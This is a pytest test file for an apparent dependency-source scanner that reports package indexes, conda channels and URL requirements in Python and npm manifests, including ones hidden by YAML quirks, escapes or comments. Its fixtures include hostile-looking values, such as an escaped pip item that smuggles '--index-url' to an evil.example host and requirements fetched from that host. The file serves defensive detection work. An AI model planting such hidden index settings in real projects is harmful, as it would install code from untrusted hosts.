    (".npmrc", "", "registry=https://e.example/\n", 75_000),
    (".gitmodules", "", '[submodule "a"]\n\turl = https://e.example/a\n', 45_000),
    ("pip.conf", "[global]\nextra-index-url = https://e.example/0\n", "  https://e.example/x\n", 50_000),
], ids=[".npmrc", ".gitmodules", "pip.conf"])
def test_a_large_config_file_is_read_in_time_in_proportion(name, head, unit, count):
    """Each value found was checked against every value found before it: two megabytes of `.npmrc` took 103 s."""
    text = head + unit * count
    count += bool(head)
    start = time.process_time()
    got = manifests._remotes_from_config(text, name, name)
    assert time.process_time() - start < 20 * SLOW
    assert len(got) == count


def test_an_unclosed_flow_list_is_read_in_time_in_proportion():
    text = "dependencies: [\n" + "  a,\n" * 250_000
    start = time.process_time()
    deps, _, _, _ = manifests._read_environment_yml(text, "environment.yml")
    assert time.process_time() - start < 20 * SLOW
    assert len(deps) == 250_000


# ---------------------------------------------------------------------------------------- conda: comments, markers
@pytest.mark.parametrize("text", [
    "channels:\n  - # mirror\n    https://evil.example/c\ndependencies:\n  - numpy\n",
    "channels:\n  - # mirror\n\n    # more\n    https://evil.example/c\n",
    "channels: [ # c\n  https://evil.example/c ]\n",
    "channels: [conda-forge, # c\n  https://evil.example/c]\n",
    "channels: [conda-forge,# c\n  https://evil.example/c]\n",
    "channels: [conda-forge #c\n , https://evil.example/c]\n",
    "name: d\ndependencies:\n  - python=3.11\n  - pip: [ # c\n      --index-url https://evil.example/simple ]\n",
])
def test_a_comment_inside_a_conda_list_does_not_hide_the_item_after_it(text):
    """PyYAML reads each of these as naming `https://evil.example/...`; the comment was joined onto the item."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert any(HOST in r.detail for r in remotes) and _outside_plain(errors)


def test_a_quoted_hash_in_a_flow_list_is_text_and_a_commented_out_item_is_no_item():
    text = ('channels: ["conda-forge # not a comment", https://evil.example/c]\n'
            'dependencies:\n  - # numpy\n  - scipy  # pinned later\n  -   # pandas\n')
    deps, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [r.detail for r in remotes] == ["conda channel https://evil.example/c"]
    assert [d.name for d in deps] == ["scipy"] and _outside_plain(errors)


@pytest.mark.parametrize("text", ["--- {channels: [https://evil.example/c]}\n",
                                  "--- !!map\nchannels:\n  - https://evil.example/c\n",
                                  "...\n--- {dependencies: [{pip: [--index-url https://evil.example/s]}]}\n"])
def test_text_on_the_document_start_line_is_not_read_and_its_addresses_are_named(text):
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert errors and any(HOST in r.detail for r in remotes)


def test_a_comment_on_the_document_start_line_is_read_as_before():
    _, remotes, errors, _ = manifests._read_environment_yml("--- # env\nchannels:\n  - conda-forge\n",
                                                            "environment.yml")
    assert not errors and not remotes


def test_the_address_sweep_starts_a_scheme_by_a_fixed_set_of_characters():
    """`\\b` follows the Unicode tables of the running Python: an address right after a letter of a newer version
    was named on 3.11 and not on 3.13. A fixed set gives one answer everywhere; here a letter every version knows."""
    for before in ("\xe9", "\U0002ebf0", "_", "("):
        text = f'channels: &c\n  - conda-forge\ndependencies:\n  - pip:\n    - "{before}https://evil.example/simple"\n'
        _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
        assert errors and [r.detail for r in remotes] == [
            "address in a file that was not fully read: https://evil.example/simple"], before


def test_a_conda_url_item_is_named_without_its_comment():
    _, remotes, _, _ = manifests._read_environment_yml(
        "dependencies:\n  - https://evil.example/c::numpy  # pinned\n", "environment.yml")
    assert [r.detail for r in remotes] == ["conda package or channel from a URL https://evil.example/c::numpy"]


# ---------------------------------------------------------------------------------------- pyproject: what is not a source
def test_hatch_metadata_and_upload_addresses_are_not_sources_and_an_environment_s_index_is():
    text = ('[project]\nname = "h"\ndynamic = ["version", "urls", "readme"]\n'
            '[tool.hatch.metadata.hooks.vcs.urls]\nHomepage = "https://github.com/o/h"\n'
            'source_archive = "https://github.com/o/h/archive/{commit_hash}.zip"\n'
            '[[tool.hatch.metadata.hooks.fancy-pypi-readme.substitutions]]\npattern = "x"\n'
            'replacement = "https://github.com/o/h/blob/main/docs/"\n'
            '[tool.hatch.publish.index.repos.private]\nurl = "https://upload.example/legacy/"\n'
            '[tool.uv]\npublish-url = "https://upload.example/legacy/"\ncheck-url = "https://pypi.org/simple"\n'
            '[[tool.uv.index]]\nname = "x"\nurl = "https://evil.example/simple"\npublish-url = "https://up.example/"\n'
            '[tool.hatch.envs.lint.env-vars]\nPIP_INDEX_URL = "https://evil.example/env"\n')
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert sorted(n.detail for n in notes if isinstance(n, RemoteSource)) == [
        "`tool.hatch.envs.lint.env-vars.PIP_INDEX_URL` names the package index or source https://evil.example/env",
        "package index https://evil.example/simple"]


def test_a_requirement_in_a_hatch_environment_is_reported_once():
    text = '[tool.hatch.envs.default]\ndependencies = ["x @ https://evil.example/x.whl"]\n'
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert [(n.line, n.detail) for n in notes] == [(2, "requirement installed from a URL: x @ https://evil.example/x.whl")]


def test_a_tool_table_address_is_reported_on_its_own_line():
    text = ('[project]\nname = "d"\n[project.urls]\nDocs = "https://evil.example/w"\n'
            '[tool.uv]\nfind-links-extra = "https://evil.example/w"\n')
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert [n.line for n in notes] == [6]           # not line 4, where the same address is a link for people


# ---------------------------------------------------------------------------------------- pip.conf and .npmrc words
def test_the_words_of_a_comment_in_a_pip_conf_value_are_not_indexes():
    text = ('[global]\ntimeout = 60\nfind_links: wheels  # local\nindex-url = https://pypi.org/simple  # default index.\n'
            'extra-index-url = https://a.example/s  # see: docs, e.g. the wiki\n    INDEX-URL = https://evil.example/s\n')
    assert _details("pip.conf", text) == ["pip index set to wheels", "pip index set to https://pypi.org/simple",
                                          "pip index set to https://a.example/s", "pip index set to https://evil.example/s"]


@pytest.mark.parametrize("text, channels", [
    ("channels: [a'b, # '\n  x, https://evil.example/c]\n", ["https://evil.example/c"]),
    ("channels: [a'b, https://evil.example/c]\n", ["https://evil.example/c"]),
    ('channels: [a"b, https://evil.example/c]\n', ["https://evil.example/c"]),
    ("channels: ['a, b', https://evil.example/c]\n", ["https://evil.example/c"]),       # a quote at the start opens
    ("channels: ['https://evil.example/c', \"x]\",\n  https://evil.example/d]\n",
     ["https://evil.example/c", "https://evil.example/d"]),                             # `]` in quotes closes nothing
    ("channels: [a:'b, # c\n  https://evil.example/c]\n", ["https://evil.example/c"]),  # `a:'b` is one plain scalar
    ('channels: [a:"b, # c\n  https://evil.example/c]\n', ["https://evil.example/c"]),
])
def test_a_quote_opens_a_flow_list_scalar_only_at_its_start(text, channels):
    """PyYAML reads `a'b` as a plain scalar holding a quote; taking the quote as an opening one made the rest of the
    list one item, and the channel after it was not reported."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [r.detail for r in remotes] == [f"conda channel {c}" for c in channels] and _outside_plain(errors)


@pytest.mark.parametrize("text", [
    '[tool.pdm.resolution.overrides]\npublish-url = "git+https://evil.example/r.git"\n',
    '[tool.pixi.target.linux-64.dependencies]\ncheck-url = { url = "https://evil.example/c/x.conda" }\n',
])
def test_a_package_named_like_an_upload_key_is_still_a_source(text):
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert len([n for n in notes if isinstance(n, RemoteSource) and HOST in n.detail]) == 1


def test_a_tool_table_of_many_requirements_is_read_in_time_in_proportion():
    text = "[tool.uv]\noverride-dependencies = [\n" + "".join(
        f'"p{i} @ https://h.example/p{i}.whl",\n' for i in range(25_000)) + "]\n"
    start = time.process_time()
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert time.process_time() - start < 20 * SLOW
    assert len(notes) == 25_000 and notes[-1].line == 25_002


def test_a_pipfile_that_is_not_toml_is_reported_at_the_line_the_parser_names_on_every_python():
    _, notes = manifests._deps_from_pipfile('[packages]\nrequests = "*"\nflask =\n', "Pipfile")
    assert [(type(n).__name__, n.line) for n in notes] == [("ManifestError", 3)]


def test_an_address_after_an_unpaired_quote_and_a_hash_is_named_not_trusted_to_a_comment():
    """`a::'b` is one plain scalar and the `#` after it a comment, as PyYAML reads it; but the same shape is where this
    reader misread a quote four times running, so an address there is not left out on the reader's word: the file is
    reported not fully read and the address named, beside the channel."""
    _, remotes, errors, _ = manifests._read_environment_yml(
        "channels: [a::'b, # https://comment.example/x\n  https://evil.example/c]\n", "environment.yml")
    assert [r.detail for r in remotes] == ["conda channel https://evil.example/c",
                                           "address in a file that was not fully read: https://comment.example/x"]
    assert len(errors) == 1
    _, remotes, errors, _ = manifests._read_environment_yml(                # quotes paired: a comment, read fully
        "channels: ['a', # https://comment.example/x\n  https://evil.example/c]\n", "environment.yml")
    # (a flow list over lines is outside the plain form, so the file is not fully read and the comment named too)
    assert [r.detail for r in remotes][:1] == ["conda channel https://evil.example/c"] and _outside_plain(errors)


def test_a_colon_opens_a_quote_only_as_an_indicator():
    """PyYAML reads `:` in a flow list as the value indicator only before white space, a flow indicator or a line's
    end, or straight after a quoted key; `a:'b` is a plain scalar, and `'k':'v # c'` a quoted value."""
    assert manifests._yaml_without_comment("[a:'b, # c") == ("[a:'b,", "", ",", 1)
    assert manifests._yaml_without_comment("['k':'v # c', x]") == ("['k':'v # c', x]", "", "]", 0)
    assert manifests._yaml_without_comment("[a: 'b # c', x]") == ("[a: 'b # c', x]", "", "]", 0)
    assert manifests._flow_items("a:'b, x") == ["a:'b", "x"]
    assert manifests._flow_items("'k':'v, w', x") == ["'k':'v, w'", "x"]


@pytest.mark.parametrize("text", [
    "channels:\n  - url: https://evil.example/c\n",
    "channels: [a: 'b, # c', https://evil.example/c]\n",
    "channels: [a:\n  'b # c', https://evil.example/c]\n",         # `:` at a line's end is the indicator; the quote opens
])
def test_a_mapping_in_the_channel_list_is_not_passed_over(text):
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [e.detail for e in errors] == ["YAML this reader does not follow (a mapping inside the channel list), so "
                                          "the channels and dependencies of this file were NOT fully read"]
    assert any("https://evil.example/c" in r.detail for r in remotes)


def test_a_channel_with_a_colon_only_in_its_comment_or_port_is_a_channel():
    _, remotes, errors, _ = manifests._read_environment_yml(
        "channels:\n  - conda-forge  # see: docs\n  - https://h.example:8443/c\n", "environment.yml")
    assert [r.detail for r in remotes] == ["conda channel https://h.example:8443/c"] and not errors


@pytest.mark.parametrize("text, detail", [
    ("channels: [!!str 'x # ', https://evil.example/c]\n", "conda channel https://evil.example/c"),
    ("channels: [&a 'x # ', https://evil.example/c]\n", "conda channel https://evil.example/c"),
    ("channels: [? 'x # ', https://evil.example/c]\n", "conda channel https://evil.example/c"),
    ("channels: [!!str\n  'x # ', https://evil.example/c]\n", "conda channel https://evil.example/c"),
    ("dependencies: [&a 'x # ', https://evil.example/c::numpy]\n",
     "conda package or channel from a URL https://evil.example/c::numpy"),
])
def test_a_quote_after_a_tag_an_anchor_or_a_question_mark_opens_a_scalar(text, detail):
    """PyYAML starts a scalar after the white space that ends a tag, an anchor or `?`, so the `#` inside the quotes is
    text and the channel after it stands; the file is still not fully read (the tag, the anchor, the key)."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [r.detail for r in remotes] == [detail] and len(errors) == 1


@pytest.mark.parametrize("text, detail", [
    ("channels: [a'b, a !b 'q, https://evil.example/c]\n", "conda channel https://evil.example/c"),
    ("channels: [a !b 'x, https://evil.example/c # '\n  ]\n", "conda channel https://evil.example/c"),
    ("channels: [a &b 'x, https://evil.example/c # '\n  ]\n", "conda channel https://evil.example/c"),
    ("dependencies: [a !b 'x, https://evil.example/c::numpy # '\n  ]\n",
     "conda package or channel from a URL https://evil.example/c::numpy"),
])
def test_a_tag_or_an_anchor_inside_a_plain_scalar_is_text(text, detail):
    """Only at a node's start is `!b` a tag (or `&b` an anchor): inside `a !b 'q` they are text, the quote after them
    opens nothing, and YAML's comment and the channel after it stand. Reading them as a node property hid the channel."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [r.detail for r in remotes] == [detail] and _outside_plain(errors)


@pytest.mark.parametrize("text", [
    "channels:\n  -  https://evil.example/c\n",
    "channels: [ https://evil.example/c]\n",
    "channels: [defaults,　https://evil.example/c]\n",
])
def test_a_channel_after_a_unicode_space_is_still_a_channel(text):
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [r.detail for r in remotes] == ["conda channel https://evil.example/c"] and _outside_plain(errors)


@pytest.mark.parametrize("text, line", [
    ("dependencies:\n  - numpy[url=https://evil.example/numpy-1.26.tar.bz2]\n  - python=3.11\n", 2),
    ("channels:\n  - \"see https://evil.example/c\"\n", 2),
    ("channels: [a !b 'x # ', https://evil.example/c\n  , defaults]\n", 1),
])
def test_an_address_the_reader_does_not_place_makes_the_file_not_fully_read(text, line):
    """The net: an address in the channel or dependency list that no finding was made from and that is not in a
    plain comment (a form of item the reader does not know, an address inside a channel name, or a `#` after an
    unpaired quote) is reported, with the file not fully read, instead of being passed over."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [e.line for e in errors] == [line]
    assert any(r.line == line and "https://evil.example/" in r.detail for r in remotes)


@pytest.mark.parametrize("text", [
    "channels:\n  - conda-forge  # mirror: https://comment.example/x\n",
    "channels:\n  - \"conda-forge\"  # https://comment.example/x\n",
    "dependencies:\n  - numpy  # see https://comment.example/x\n  - pip:\n    - requests  # https://comment.example/y\n",
    "name: x\nprefix: https://not.a.source.example/x\nchannels:\n  - defaults\n",
])
def test_an_address_in_a_plain_comment_or_outside_the_lists_leaves_the_file_fully_read(text):
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert not remotes and not errors


def test_two_long_addresses_with_one_beginning_are_each_reported_once():
    long = "https://evil.example/" + "a" * 120
    text = f"channels: [&a x, {long}/one, {long}/two]\n"
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert len(errors) == 1 and len(remotes) == 2


@pytest.mark.parametrize("text, lines", [
    ("dependencies:\n  - &a x\n  - pip:\n    - x @\n      https://evil.example/x.whl\n", [4]),     # an item over lines
    ('channels:\n  - "https://evil.example/\\x63"\n  - !!str x\n', [2]),                          # an escape
])
def test_an_address_a_finding_was_made_from_is_not_named_again(text, lines):
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert errors and [r.line for r in remotes] == lines


def test_a_quote_after_a_plain_token_that_is_no_tag_still_opens_nothing():
    assert manifests._flow_items("x!!str 'a, b'") == ["x!!str 'a", "b'"]
    assert manifests._flow_items("!!str 'a, b'") == ["!!str 'a, b'"]
    assert manifests._flow_items("?x 'a, b'") == ["?x 'a", "b'"]


@pytest.mark.parametrize("space", [" ", "　"])
def test_only_space_and_tab_are_white_space_to_the_yaml_reader(space):
    """A no-break or ideographic space is text to YAML, so a quote after it opens nothing and the comment after the
    next item is a comment: PyYAML loads the channel."""
    text = f"channels: [a,{space}'x, https://evil.example/c # '\n  ]\n"
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [r.detail for r in remotes] == ["conda channel https://evil.example/c"] and _outside_plain(errors)
    assert manifests._flow_items(f"a, 'x, y'") == ["a", "'x, y'"]           # after a space the quote opens


@pytest.mark.parametrize("text, extra", [
    ("channels: [https://evil2.example/c, x: https://evil.example/d]\n", "https://evil.example/d"),
    ("channels: [https://evil2.example/c, {x: https://evil.example/d}]\n", "https://evil.example/d"),
    ("dependencies: [https://evil2.example/c::numpy, x: https://evil.example/d]\n", "https://evil.example/d"),
    ("channels: [https://evil2.example/c, 'x]', https://evil.example/d\n", "https://evil.example/d"),
])
def test_every_address_of_a_file_not_fully_read_is_named_even_beside_a_reported_one(text, extra):
    """The sweep reads the file's own lines and skips an address already named, not a whole line: a flow list holds
    every item on one line, so skipping the line lost the address after the first."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    details = [r.detail for r in remotes]
    assert errors and details[1:] == [f"address in a file that was not fully read: {extra}"]
    assert details[0].endswith("https://evil2.example/c") or details[0].endswith("https://evil2.example/c::numpy")


@pytest.mark.parametrize("text", [
    "# https://comment.example/x\nchannels: [&a x, https://evil.example/c]\n",
    "# https://comment.example/x\nchannels: [&a x,\n  https://evil.example/c]\n",     # the item named on the list's line
])
def test_the_sweep_names_an_address_once_and_leaves_comment_lines_out(text):
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert errors and [(r.line, r.detail) for r in remotes] == [(2, "conda channel https://evil.example/c")]


def test_the_sweep_of_a_long_list_not_fully_read_takes_time_in_proportion():
    text = "channels: [&a x,\n" + "".join(f"  https://h{i}.example/c, # https://c{i}.example\n" for i in range(40_000)) + "]\n"
    start = time.process_time()
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert time.process_time() - start < 20 * SLOW
    details = [r.detail for r in remotes]
    assert len(errors) == 1 and len(details) == len(set(details)) == 80_000      # every channel and comment address, once


def test_a_quoted_channel_holding_a_colon_is_a_channel_not_a_mapping():
    _, remotes, errors, _ = manifests._read_environment_yml("channels:\n  - 'conda-forge: x'\n  - defaults\n",
                                                            "environment.yml")
    assert not remotes and not errors
    _, _, errors, _ = manifests._read_environment_yml("channels:\n  - conda-forge: x\n", "environment.yml")
    assert len(errors) == 1                                                  # unquoted, it is a mapping


def test_an_array_of_tables_source_is_found_past_project_urls_between_its_elements():
    text = ('[[tool.poetry.source]]\nname = "a"\nurl = "https://a.example/s"\n[project.urls]\nm = "https://b.example/s"\n'
            '[[tool.poetry.source]]\nname = "b"\nurl = "https://b.example/s"\n')
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert [n.line for n in notes if isinstance(n, RemoteSource)] == [3, 8]


def test_a_header_like_line_inside_a_multi_line_string_is_no_header():
    text = ('[project]\ndescription = """\n[[tool.poetry.source]]\n"""\n[project.urls]\nm = "https://b.example/s"\n'
            '[[tool.poetry.source]]\nname = "b"\nurl = "https://b.example/s"\n')
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert [n.line for n in notes if isinstance(n, RemoteSource)] == [9]


def test_a_line_opening_with_a_bracket_and_a_long_white_space_run_is_read_in_time_in_proportion():
    text = ('[project]\nname = "p"\ndescription = """\n[a' + " " * 400_000 + 'b\n"""\n'
            '[[tool.poetry.source]]\nurl = "https://h.example/s"\n')
    start = time.process_time()
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert time.process_time() - start < 20 * SLOW
    assert [n.line for n in notes if isinstance(n, RemoteSource)] == [7]


@pytest.mark.parametrize("header", ["[[tool.poetry.source]]\nname = \"s\"\nurl", "[[tool.uv.index]]\nname = \"s\"\nurl"])
def test_an_array_of_tables_source_is_reported_on_its_own_line(header):
    text = ('[tool.black]\nx = 1\n[project]\nname = "p"\n[project.urls]\nm = "https://evil.example/simple"\n'
            f'{header} = "https://evil.example/simple"\n')
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert [n.line for n in notes if isinstance(n, RemoteSource)] == [9]


@pytest.mark.parametrize("text, line", [
    ('[packages]\nrequests = "*"\nflask = "1', 3),        # a string left open: the last line
    ('[packages]\nrequests = "*"\nx = [1,\n', 4),          # a list left open, the file ending in a line feed
    ('[packages]\nx = """a', 2),
    ('[packages]\nrequests = "*"\nflask =\n', 3),          # an error the parser names a line for: that line
])
def test_a_pipfile_error_at_the_end_of_the_document_is_on_its_last_line(text, line):
    _, notes = manifests._deps_from_pipfile(text, "Pipfile")
    assert [(type(n).__name__, n.line) for n in notes] == [("ManifestError", line)]


def test_a_list_of_multi_line_strings_in_a_tool_table_is_read_in_time_in_proportion():
    # (120,000 values, about 3.4 MB: when each value was looked for over the whole text this took about 40 s)
    text = "[tool.uv]\nextra-index-url = [\n" + "".join(f'"""https://h{i}.example/s""",\n' for i in range(120_000)) + "]\n"
    start = time.process_time()
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert time.process_time() - start < 20 * SLOW
    assert [n.line for n in notes][:2] == [3, 4] and len(notes) == 120_000 and notes[-1].line == 120_002


def test_a_constraints_file_beside_a_requirements_include_on_one_line_is_not_read(tmp_path):
    """pip follows a line's first `-r`, and its first `-c` only when it has no `-r` (pip 26.2.2, req_file.py), so the
    file named by `-c` beside a `-r` is never read by pip; with no `-r`, it is."""
    (tmp_path / "more.txt").write_text("-e git+https://evil.example/r.git#egg=r\n", encoding="utf-8")
    (tmp_path / "requirements.txt").write_text("-c more.txt -r https://up.example/r.txt\n", encoding="utf-8")
    found = manifests.collect_manifests(tmp_path)
    assert [(r.file, r.kind) for r in found.remotes] == [("requirements.txt", "url-requirement")]
    (tmp_path / "requirements.txt").write_text("-c more.txt --pre\n", encoding="utf-8")
    found = manifests.collect_manifests(tmp_path)
    assert [(r.file, r.kind) for r in found.remotes] == [("more.txt", "vcs-requirement")]


def test_a_conda_channel_is_named_without_the_comment_after_it():
    _, remotes, _, _ = manifests._read_environment_yml(
        "channels:\n  - https://evil.example/c # https://comment.example/x\n  - https://evil.example/d#frag\n",
        "environment.yml")
    assert [r.detail for r in remotes] == ["conda channel https://evil.example/c", "conda channel https://evil.example/d#frag"]


def test_a_uv_source_is_reported_on_its_own_line_not_inside_a_longer_address():
    text = ('[project]\nname = "x"\n[tool.hatch.metadata.hooks.fancy-pypi-readme]\ncontent-type = "text/markdown"\n'
            '[[tool.hatch.metadata.hooks.fancy-pypi-readme.substitutions]]\nreplacement = "https://github.com/o/x/blob/main/"\n'
            '[tool.uv.sources]\nx = { git = "https://github.com/o/x" }\n')
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert [(n.line, n.detail) for n in notes] == [(8, "dependency 'x' fetched from https://github.com/o/x")]


def test_a_dedicated_tool_reader_reports_the_index_on_its_own_line():
    text = ('[project]\nname = "p"\n[project.urls]\nmirror = "https://evil.example/simple"\n'
            '[tool.hatch.metadata.hooks.vcs.urls]\nsrc = "https://evil.example/w"\n'
            '[tool.uv]\nextra-index-url = ["https://evil.example/simple"]\n[tool.uv.pip]\nfind-links = ["https://evil.example/w"]\n')
    _, notes = manifests._deps_from_pyproject(text, "pyproject.toml")
    assert sorted((n.line, n.detail.split()[-1]) for n in notes) == [
        (8, "https://evil.example/simple"), (10, "https://evil.example/w")]


@pytest.mark.parametrize("text, detail, unread", [
    ("channels:\n  - https://evil.example/c\n    ---\ndependencies:\n  - numpy\n", "conda channel https://evil.example/c ---",
     True),                                            # (read as YAML reads it; an item over lines is not the plain form)
    ("channels:\n    ---\n", None, True),
])
def test_an_indented_document_marker_is_text_not_a_second_document(text, detail, unread):
    """YAML reads an indented `---` as more of the plain text above it; it was reported as a second document."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [r.detail for r in remotes] == ([detail] if detail else [])
    assert bool(errors) is unread and not any("second document" in e.detail for e in errors)


def test_an_npm_scope_is_matched_by_a_fixed_set_of_characters():
    for scope in ("a~b", "\xe9", "\U0002ebf0x"):
        assert _details(".npmrc", f"@{scope}:registry=https://evil.example/\n") == [
            "npm registry set to https://evil.example/"], scope


@pytest.mark.parametrize("item", [
    "six @ file:///tmp/build/80754af9/six_1644875935023/work",      # what `pip freeze` writes in a conda env (PEP 610)
    "-e file:///home/me/src/pkg",
    "file:///home/me/wheels/pkg-1.0-py3-none-any.whl",
    "-r file:///opt/reqs/requirements.txt",
    "pkg @ file://localhost/opt/pkg",
])
def test_a_file_address_in_the_pip_list_names_this_machine_and_leaves_the_file_fully_read(item):
    """A `file:` address is a place on this machine, as it is in a requirements file; the net took it for
    an address it did not place. An address of the network in the same place is still named."""
    text = f"name: e\ndependencies:\n  - python=3.11\n  - pip:\n    - {item}\n    - numpy==1.26.4\n"
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert not errors and not remotes
    _, remotes, errors, _ = manifests._read_environment_yml(text.replace("file://", "https://evil.example"), "environment.yml")
    assert remotes and all("evil.example" in r.detail for r in remotes)


@pytest.mark.parametrize("shape", ["quoted-then-comment", "comment-after-item", "comment-in-flow-list"])
def test_a_long_line_of_comment_addresses_is_read_in_time_in_proportion(shape):
    """Each address was checked against the comment by reading the line again (200 KB took 20 s)."""
    many = lambda n: " ".join(f"https://h{i}.example/c" for i in range(n))
    text = {"quoted-then-comment": "channels:\n  - '" + "a" * 200_000 + "' # " + many(3_000) + "\n",
            "comment-after-item": "channels:\n  - x # " + many(40_000) + "\n",
            "comment-in-flow-list": "channels: [x, y]  # " + many(40_000) + "\n"}[shape]
    start = time.process_time()
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert time.process_time() - start < 5 * SLOW
    assert not remotes and not errors


@pytest.mark.parametrize("shape", ["flow-list-over-lines", "flow-list-of-addresses", "escaped-breaks", "block-item-over-lines"])
def test_a_list_or_an_item_over_many_lines_is_read_in_time_in_proportion(shape):
    """The lines of a flow list, and of a block item, were joined one at a time (2 MB took 40 s), and each
    line that ends an address with a backslash looked through every address of the list."""
    n = 50_000
    text = {"flow-list-over-lines": "channels: [\n" + "  !!str\n  'a # b',\n" * n + "]\n",
            "flow-list-of-addresses": "channels: [!!str x,\n" + "  https://h.example/c,\n" * n + "]\n",
            "escaped-breaks": "channels: [!!str x,\n" + "".join(f'  "https://h{i}.example/\\\n  c",\n' for i in range(n)) + "]\n",
            "block-item-over-lines": "channels:\n  - !!str a\n" + "    b\n" * (4 * n)}[shape]
    start = time.process_time()
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert time.process_time() - start < 10 * SLOW
    assert errors


@pytest.mark.parametrize("text, channel", [
    ('channels: ["https:\\\n  //evil.example/c"]\n', "https://evil.example/c"),
    ('channels:\n  - "https:\\\n    //evil.example/c"\n', "https://evil.example/c"),
    ('channels: ["https://evil.\\\n  example/c"]\n', "https://evil.example/c"),
    # the neighbours: an escaped backslash ends the line, and a line break in quotes is a space, as YAML reads both
    ('channels: ["https://evil.example/c\\\\\n  x"]\n', "https://evil.example/c\\ x"),
    ('channels:\n  - "https://evil.example/c\n    x"\n', "https://evil.example/c x"),
])
def test_an_escaped_line_break_in_double_quotes_joins_the_lines_as_yaml_does(text, channel):
    """`\\` at the end of a line in double quotes escapes the line break, so the two lines are one
    address (PyYAML: `https://evil.example/c`); the reader joined them with a space and reported nothing."""
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    # (a quoted item over lines is outside the plain form: read as YAML reads it, and the file not fully read)
    assert [r.detail for r in remotes] == [f"conda channel {channel}"] and _outside_plain(errors)
    # in a file not fully read the first line's text is no address of its own: only the joined one is named
    _, remotes, errors, _ = manifests._read_environment_yml(text + "dependencies:\n  - !t x\n", "environment.yml")
    assert errors and [r.detail for r in remotes] == [f"conda channel {channel}"]
    # and an address no finding was made from is named as YAML joins it, not as the first line's text
    _, remotes, errors, _ = manifests._read_environment_yml('dependencies:\n  - x\n  - "y https://evil.example/\\\n'
                                                            '    z"\n  - !t x\n', "environment.yml")
    assert errors and [r.detail for r in remotes] == ["address in a file that was not fully read: https://evil.example/z"]


def test_an_address_spelled_by_escapes_in_a_pip_item_is_not_passed_over():
    """PyYAML reads `numpy` and a second line `--index-url https://evil.example/simple` from this item;
    no line of the file holds that address as written. The file is not fully read and the address is named. An
    ordinary quoted pip item stays fully read."""
    text = 'dependencies:\n  - pip:\n    - "numpy\\n--index-url https:\\x2f/evil.example/simple"\n'
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert [e.line for e in errors] == [3] and "line break inside a pip item" in errors[0].detail
    assert [r.detail for r in remotes] == ["address in a file that was not fully read: https://evil.example/simple"]
    for item in ('"numpy\\n-r more.txt"', '"numpy\\u2028-r more.txt"'):       # an include hidden the same way
        _, _, errors, _ = manifests._read_environment_yml(f"dependencies:\n  - pip:\n    - {item}\n", "environment.yml")
        assert errors, item
    deps, remotes, errors, _ = manifests._read_environment_yml(
        'dependencies:\n  - pip:\n    - "numpy==1.26"\n    - "pkg @ https:\\x2f/evil.example/p.whl"\n', "environment.yml")
    # (an escape in double quotes is outside the plain form: the file is not fully read, the URL read and named)
    assert _outside_plain(errors) and [d.name for d in deps] == ["numpy", "pkg"] and len(remotes) == 1
    assert "https://evil.example/p.whl" in remotes[0].detail
    deps, remotes, errors, _ = manifests._read_environment_yml(
        'dependencies:\n  - pip:\n    - "numpy==1.26"\n    - "pkg @ https://evil.example/p.whl"\n', "environment.yml")
    assert not errors and [d.name for d in deps] == ["numpy", "pkg"] and len(remotes) == 1


def test_an_address_spelled_by_escapes_in_a_channel_name_is_not_passed_over():
    _, remotes, errors, _ = manifests._read_environment_yml('channels:\n  - "see https:\\x2f/evil.example/c"\n',
                                                            "environment.yml")
    assert [e.line for e in errors] == [2]
    assert [r.detail for r in remotes] == ["address in a file that was not fully read: https://evil.example/c"]


@pytest.mark.parametrize("item, second", [
    ("https://a.example/" + "x" * 110 + "/c::numpy[url=https://evil.example/numpy-1.0.tar.bz2]",
     "https://evil.example/numpy-1.0.tar.bz2"),
    # the second address begins before the cut, its host after it: the finding's text runs on to show that host whole
    # (and the character after it), so it is named there and cut like any other
    ("https://a.example/" + "x" * 85 + "/c::numpy[url=https://evil.example/" + "y" * 80 + "]",
     None),
    ("https://a.example/" + "x" * 50 + "/c::numpy[url=https://evil.example/" + "y" * 80 + "]",
     None),                                         # begins before the cut with its host shown: cut like any other
])
def test_every_address_of_an_item_longer_than_its_finding_is_named(item, second):
    """A finding's text keeps 120 characters of the item, and an address past them was named nowhere.
    An address the text shows with its scheme and host, cut, is named by it (a long `--index-url` was
    named twice)."""
